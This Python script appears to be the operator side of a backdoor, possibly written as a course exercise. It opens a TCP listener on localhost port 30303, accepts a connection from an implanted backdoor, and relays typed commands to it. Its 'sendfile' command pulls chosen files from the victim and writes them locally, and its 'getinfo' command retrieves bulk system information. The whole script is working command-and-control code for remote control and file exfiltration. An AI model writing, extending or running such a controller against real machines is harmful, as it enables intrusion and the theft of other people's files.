import socket
import struct

HOST = "127.0.0.1"  # Standard loopback interface address (localhost)
PORT = 30303  # Port to listen on (non-privileged ports are > 1023)
storedfilename=""

def recv_exact(conn,n):
    buf = bytearray()
    while len(buf) < n:
        chunk = conn.recv(n - len(buf))
        if not chunk:
            return None
        buf += chunk
    return bytes(buf)


def recv_frame(conn):
    header = recv_exact(conn,4)

    if header is None:
        return "error"
    (length,) = struct.unpack(">I", header)
    return recv_exact( conn,length)


def main():
    global s

    # creat a socket object s
    with (socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s):
        #bind the socket to a port and ip
        s.bind((HOST, PORT))
        #start listining to on this this port
        s.listen()
    #waiting for a connection
        conn, addr = s.accept()
        with conn:
            print(f"Connected by {addr}")
            data=conn.recv(1024)
            print(data)
            # now start a loop. in each iteration you read the input command, send it to
            #backdoor and finally get the response from backdoor. if the command is "exit"
            #you exit the loop
            while True:
                data=input("enter command")
                conn.send(data.encode())
                if data.lower()=="sendfile":
                    path=input("enter path")
                    conn.send(path.encode())
                    storedfilename=input("enter filename to store the recieved file:")
                    result=recv_frame(conn)
                    if (result is None) or (result == "error"):
                        print("sendfile failed or file not found\n")
                        continue
                    with open(storedfilename, "wb") as fh:
                        fh.write(result)
                        print("send file succeeded\n")
                        continue
                if data=="exit":
                    break
                #in case of sending getinfo then the expected response is huge
                #so you will try to read 64000 bytes
                if data.lower()=="getinfo":
                    data = conn.recv(64000).decode()
                    print(data)
                else:
                    data=conn.recv(1024).decode()
                    print(data)

main()